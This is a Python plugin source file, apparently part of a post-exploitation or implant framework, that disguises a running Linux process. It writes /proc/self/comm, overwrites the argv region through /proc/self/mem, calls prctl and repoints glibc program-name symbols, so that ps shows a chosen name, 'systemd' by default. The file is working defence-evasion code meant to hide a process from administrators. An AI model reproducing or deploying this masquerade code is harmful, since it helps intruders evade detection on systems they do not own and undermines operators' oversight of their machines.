"""Linux process masquerade/hide using Python standard library only.

The plugin combines the former lprocesshide and lmasquerade behaviour:
- writes /proc/self/comm;
- overwrites /proc/self/cmdline argv memory through /proc/self/stat +
  /proc/self/mem, so ps -ef shows the configured name instead of the real
  Python command line;
- updates Python sys.argv[0];
- optionally improves glibc program-name diagnostics through ctypes when
  the standard-library ctypes module provides CDLL.

No third-party dependency is required, and ctypes is optional: minimal
Python builds that omit ctypes or expose no ctypes.CDLL still hide the
process command line through /proc/self/mem.
"""
import os
import sys

PLUGIN = {
    "name": "Linux 进程隐藏/伪装",
    "commands": ["lprocesshide"],
    "platform": "linux",
    "risk": "R2",
    "description": "Change Linux process comm, argv memory and argv[0] so ps -ef displays the configured name; standard library only with optional ctypes enhancement",
    "write_disk": False,
}


def _clean_name(value):
    text = str(value or "").replace("\x00", "").replace("\r", " ").replace("\n", " ").strip()
    if len(text) >= 2 and text[0] == text[-1] and text[0] in ("'", '"', "`"):
        text = text[1:-1].strip()
    return text or "systemd"


def _shared_buffers(runtime):
    shared = getattr(runtime, "shared", None)
    if not isinstance(shared, dict):
        return []
    buffers = shared.get("process_name_buffers")
    if not isinstance(buffers, list):
        buffers = []
        shared["process_name_buffers"] = buffers
    return buffers


def _load_ctypes():
    try:
        import ctypes
        if not hasattr(ctypes, "CDLL"):
            return None
        return ctypes
    except Exception:
        return None


def _write_proc_comm(name):
    raw = name.encode("utf-8", "replace")[:15]
    text = raw.decode("utf-8", "ignore") or "systemd"
    with open("/proc/self/comm", "w", encoding="utf-8") as handle:
        handle.write(text)
    return text


def _argv_bounds():
    with open("/proc/self/stat", "r", encoding="utf-8", errors="replace") as handle:
        data = handle.read()
    marker = data.rfind(")")
    if marker < 0:
        raise ValueError("unexpected /proc/self/stat layout")
    tail = data[marker + 2:].split()
    if len(tail) < 47:
        raise ValueError("unexpected /proc/self/stat field count")
    start = int(tail[45])
    end = int(tail[46])
    if start <= 0 or end <= start:
        raise ValueError("invalid argv memory bounds")
    return start, end


def _overwrite_cmdline_memory(name):
    start, end = _argv_bounds()
    total = end - start
    raw = name.encode("utf-8", "replace").replace(b"\x00", b"")
    if not raw:
        raw = b"systemd"
    visible = raw[:max(1, total - 1)]
    value = visible + b"\x00"
    value += b"\x00" * max(0, total - len(value))
    with open("/proc/self/mem", "r+b", buffering=0) as handle:
        handle.seek(start)
        handle.write(value[:total])
    return total, len(visible)


def _ctypes_enrich(runtime, ctypes, name, comm):
    methods = []
    try:
        libc = ctypes.CDLL(None, use_errno=True)
    except Exception:
        return methods
    try:
        prctl = libc.prctl
        prctl.argtypes = [ctypes.c_int, ctypes.c_char_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_ulong]
        prctl.restype = ctypes.c_int
        if prctl(15, ctypes.c_char_p(comm.encode("utf-8", "replace")), 0, 0, 0) == 0:
            methods.append("prctl_comm")
    except Exception:
        pass
    # Fallback argv memory overwrite through glibc's argv[0] pointer when
    # /proc/self/mem was unavailable.
    try:
        with open("/proc/self/cmdline", "rb") as handle:
            original = handle.read()
        pointer = ctypes.c_void_p.in_dll(libc, "program_invocation_name")
        address = pointer.value
        if address and original:
            raw = name.encode("utf-8", "replace").replace(b"\x00", b"") or b"systemd"
            value = raw[:max(1, len(original) - 1)] + b"\x00"
            value += b"\x00" * max(0, len(original) - len(value))
            ctypes.memmove(address, value[:len(original)], len(original))
            methods.append("glibc_argv_memmove")
    except Exception:
        pass
    buffers = _shared_buffers(runtime)
    full = name.encode("utf-8", "replace") + b"\x00"
    short = comm.encode("utf-8", "replace") + b"\x00"
    for symbol, value in (
        ("program_invocation_name", full),
        ("program_invocation_short_name", short),
        ("__progname", short),
    ):
        try:
            pointer = ctypes.c_void_p.in_dll(libc, symbol)
            buffer = ctypes.create_string_buffer(value)
            pointer.value = ctypes.addressof(buffer)
            buffers.append(buffer)
            methods.append("glibc_" + symbol)
        except Exception:
            pass
    return methods


def run(runtime, args):
    if os.name == "nt" or not sys.platform.startswith("linux"):
        return {"ok": False, "error": "lprocesshide is Linux-only"}
    requested = _clean_name((args or {}).get("new_name") or (args or {}).get("name") or "systemd")
    comm = requested.encode("utf-8", "replace")[:15].decode("utf-8", "ignore") or "systemd"
    methods = []
    warnings = []
    cmdline_hidden = False
    cmdline_total = 0
    cmdline_written = 0
    applied = comm
    try:
        applied = _write_proc_comm(comm)
        methods.append("proc_comm")
    except Exception as exc:
        warnings.append(f"proc_comm: {exc}")
    try:
        cmdline_total, cmdline_written = _overwrite_cmdline_memory(requested)
        methods.append("proc_mem_argv")
        cmdline_hidden = True
    except Exception as exc:
        warnings.append(f"proc_mem_argv: {exc}")
    try:
        sys.argv[0] = requested
        methods.append("python_argv0")
    except Exception as exc:
        warnings.append(f"python_argv0: {exc}")
    ctypes = _load_ctypes()
    if ctypes is not None:
        try:
            extra = _ctypes_enrich(runtime, ctypes, requested, comm)
            methods.extend(extra)
            if "glibc_argv_memmove" in extra:
                cmdline_hidden = True
        except Exception as exc:
            warnings.append(f"ctypes: {exc}")
    else:
        warnings.append("ctypes unavailable or missing CDLL; pure stdlib hiding used")
    requested_bytes = len(requested.encode("utf-8", "replace"))
    if cmdline_hidden and cmdline_written < requested_bytes:
        warnings.append(
            f"argv cmdline limited to {cmdline_written}/{requested_bytes} bytes by the original argv region"
        )
    result = {
        "ok": bool(cmdline_hidden or ("proc_comm" in methods and "python_argv0" in methods)),
        "requested": requested,
        "applied": applied,
        "truncated": requested_bytes > 15,
        "ps_cmdline_hidden": cmdline_hidden,
        "cmdline_total_bytes": cmdline_total,
        "cmdline_written_bytes": cmdline_written,
        "cmdline_truncated": bool(cmdline_hidden and cmdline_written < requested_bytes),
        "methods": methods,
        "ctypes_available": ctypes is not None,
        "warnings": warnings,
    }
    runtime.emit(f"Linux process identity applied: {applied}" + ("" if cmdline_hidden else " (ps cmdline not modified)"))
    return result
